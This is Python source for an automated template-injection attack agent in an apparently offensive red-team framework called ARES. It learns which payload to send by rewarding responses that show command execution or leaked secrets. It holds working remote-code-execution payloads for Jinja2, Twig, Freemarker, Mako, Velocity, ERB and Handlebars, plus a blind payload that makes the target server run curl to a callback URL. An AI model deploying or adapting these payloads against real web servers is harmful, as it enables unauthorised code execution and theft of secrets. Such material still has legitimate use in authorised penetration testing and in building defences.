"""ARES - Server-Side Template Injection Specialist (SSTI)
=============================================
This specialist exploits template engines to achieve code execution.
Template engines (Jinja2, Twig, Freemarker, etc.) render dynamic content
in web pages. When user input is rendered as template code instead of
plain text, we can inject template syntax that executes server-side code.

HOW SSTI WORKS:
  A vulnerable app renders: "Hello " + user_input using Jinja2
  If user_input is "{{7*7}}" the page shows "Hello 49"
  That means the template engine EVALUATED our input as code.
  From there, we can traverse Python's class hierarchy to reach os.popen()
  and execute arbitrary commands on the server.

DETECTION: Send {{7*7}} — if the response contains 49 (not the literal
string {{7*7}}), the template engine is evaluating our input.

ENGINE-SPECIFIC RCE PATHS:
  Jinja2:     {{cycler.__init__.__globals__.os.popen('id').read()}}
  Twig:       {{_self.env.registerUndefinedFilterCallback('system')}}
  Freemarker: <#assign ex="...Execute"?new()>${ex("id")}
  Mako:       ${__import__('os').popen('id').read()}
  ERB:        <%= system("id") %>
  Handlebars: Complex prototype chain to require('child_process')
  Velocity:   #set($x="")##$x.class.forName("java.lang.Runtime")...
  Pug/Jade:   #{7*7} with code block injection
  Smarty:     {php}system('id');{/php}

STATE SPACE (4 dimensions, ~100 states):
  1. template_engine: unk/jinja2/twig/freemarker/mako/erb/velocity
  2. sandboxed:       unk/yes/no (is there a template sandbox?)
  3. rce_path:        unk/class/config/import (which path to RCE?)
  4. last_response:   rce/eval/err/nul (did math eval? class listing? RCE?)

ACTION SPACE (18 techniques):
  Detection, Jinja2 (6 variants), Twig, Freemarker, Mako, Velocity,
  ERB, Handlebars, plus blind callback detection
"""

from __future__ import annotations

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)
from engine.exploit_taxonomy import get_all_payloads


class SSTISpecialist(SpecialistAgent):
    SPECIALIST_ID = 'ssti'
    SPECIALIST_NAME = 'Template Injection'
    ATTACK_CLASS = 'template_injection'

    AVAILABLE_ACTIONS = [
        'math_probe', 'class_traversal', 'config_leak',
        'import_probe', 'os_popen', 'subprocess_call',
        'request_object', 'self_object', 'eval_injection',
        'blind_callback',
        # Extended from taxonomy — multi-engine support
        'twig_rce', 'freemarker_rce', 'mako_rce',
        'velocity_rce', 'erb_rce', 'handlebars_rce',
        'jinja2_cycler', 'jinja2_request',
    ]

    SEED_PAYLOADS = get_all_payloads('ssti')[:30] or [
        '{{7*7}}', '${7*7}', '#{7*7}', '<%= 7*7 %>',
        '{{config}}', '{{self}}', '{{request}}',
        "{{''.__class__.__mro__[2].__subclasses__()}}",
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'math_probe': '{{7*7}}',
        'class_traversal': "{{''.__class__.__mro__[2].__subclasses__()}}",
        'config_leak': '{{config}}',
        'import_probe': "{{''.__class__.__mro__[2].__subclasses__()[X]('id',shell=True,stdout=-1).communicate()}}",
        'os_popen': "{{cycler.__init__.__globals__.os.popen('id').read()}}",
        'subprocess_call': "{{''.__class__.__mro__[2].__subclasses__()[IDX]('id',shell=True,stdout=-1).communicate()}}",
        'request_object': "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        'self_object': "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}",
        'eval_injection': "{%for x in ''.__class__.__mro__[2].__subclasses__()%}{%if 'warning'in x.__name__%}{{x()._module.__builtins__['__import__']('os').popen('id').read()}}{%endif%}{%endfor%}",
        'blind_callback': "{{''.__class__.__mro__[2].__subclasses__()[IDX]('curl CALLBACK_URL',shell=True)}}",
        # Multi-engine payloads from taxonomy
        'twig_rce': "{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}",
        'freemarker_rce': '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
        'mako_rce': "${__import__('os').popen('id').read()}",
        'velocity_rce': '#set($x="")##$x.class.forName("java.lang.Runtime").getRuntime().exec("id")',
        'erb_rce': '<%= system("id") %>',
        'handlebars_rce': '{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require(\'child_process\').execSync(\'id\')"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}',
        'jinja2_cycler': "{{cycler.__init__.__globals__.os.popen('id').read()}}",
        'jinja2_request': "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
    }

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        engine = self.specialty_knowledge.get('template_engine', 'unk')
        sandbox = self.specialty_knowledge.get('sandboxed', 'unk')
        rce_path = self.specialty_knowledge.get('rce_path', 'unk')
        resp = self._last_response_type()
        return f'eng{engine}_sb{sandbox}_rce{rce_path}_r{resp}'

    def _last_response_type(self) -> str:
        if not self.attack_history:
            return 'unk'
        last = self.attack_history[-1]
        if last.fitness_score >= 0.9: return 'rce'
        if last.fitness_score >= 0.6: return 'eval'
        if last.fitness_score >= 0.3: return 'err'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, '{{7*7}}')

        # Substitute Popen subclass index if known
        idx = self.specialty_knowledge.get('popen_index')
        if idx is not None:
            base = base.replace('[IDX]', f'[{idx}]')
            base = base.replace('[X]', f'[{idx}]')

        # Adjust for template engine
        engine = self.specialty_knowledge.get('template_engine', '')
        if engine == 'twig':
            base = base.replace('{{', '{%').replace('}}', '%}') if '{%' not in base else base
        elif engine == 'freemarker':
            base = base.replace('{{', '${').replace('}}', '}')

        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        param = ctx.params[0] if ctx.params else 'name'
        return Payload(
            type='ssti', technique=technique, raw=base,
            target=ctx.target, param_name=param,
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        result = SpecialistResult()

        # Full RCE
        if 'uid=' in body and 'gid=' in body:
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # Math evaluation confirms SSTI
        if '49' in body and '{{7*7}}' not in body and '7*7' not in body:
            result.fitness_score = 0.7
            result.reward = 5.0
            result.learned_facts['ssti_confirmed'] = True
            # Try to identify engine
            if 'jinja' in body.lower() or 'flask' in body.lower():
                result.learned_facts['template_engine'] = 'jinja2'
            return result

        # Class/subclass enumeration success
        if '__class__' in body or 'subprocess' in body or 'Popen' in body:
            result.fitness_score = 0.8
            result.reward = 6.0
            result.learned_facts['rce_path'] = 'class'
            # Try to find Popen index
            if 'Popen' in body:
                try:
                    idx = body.index('Popen')
                    # Count commas before to estimate index
                    pre = body[:idx]
                    result.learned_facts['popen_index'] = pre.count(',')
                except (ValueError, IndexError):
                    pass
            return result

        # Config/settings leak
        if 'SECRET_KEY' in body or 'DATABASE' in body or 'config' in body.lower():
            result.fitness_score = 0.6
            result.reward = 3.0
            result.learned_facts['config_leaked'] = True

        # Template error (syntax clue)
        if any(w in body.lower() for w in ['templatenotfound', 'jinja2', 'twig',
                                             'freemarker', 'mako', 'template error']):
            result.fitness_score = 0.4
            result.reward = 1.5
            for eng in ['jinja2', 'twig', 'freemarker', 'mako']:
                if eng in body.lower():
                    result.learned_facts['template_engine'] = eng

        # Sandbox block
        if 'sandbox' in body.lower() or 'security' in body.lower():
            result.fitness_score = 0.3
            result.reward = 0.5
            result.learned_facts['sandboxed'] = True

        if result.fitness_score == 0:
            result.reward = -1.0

        return result
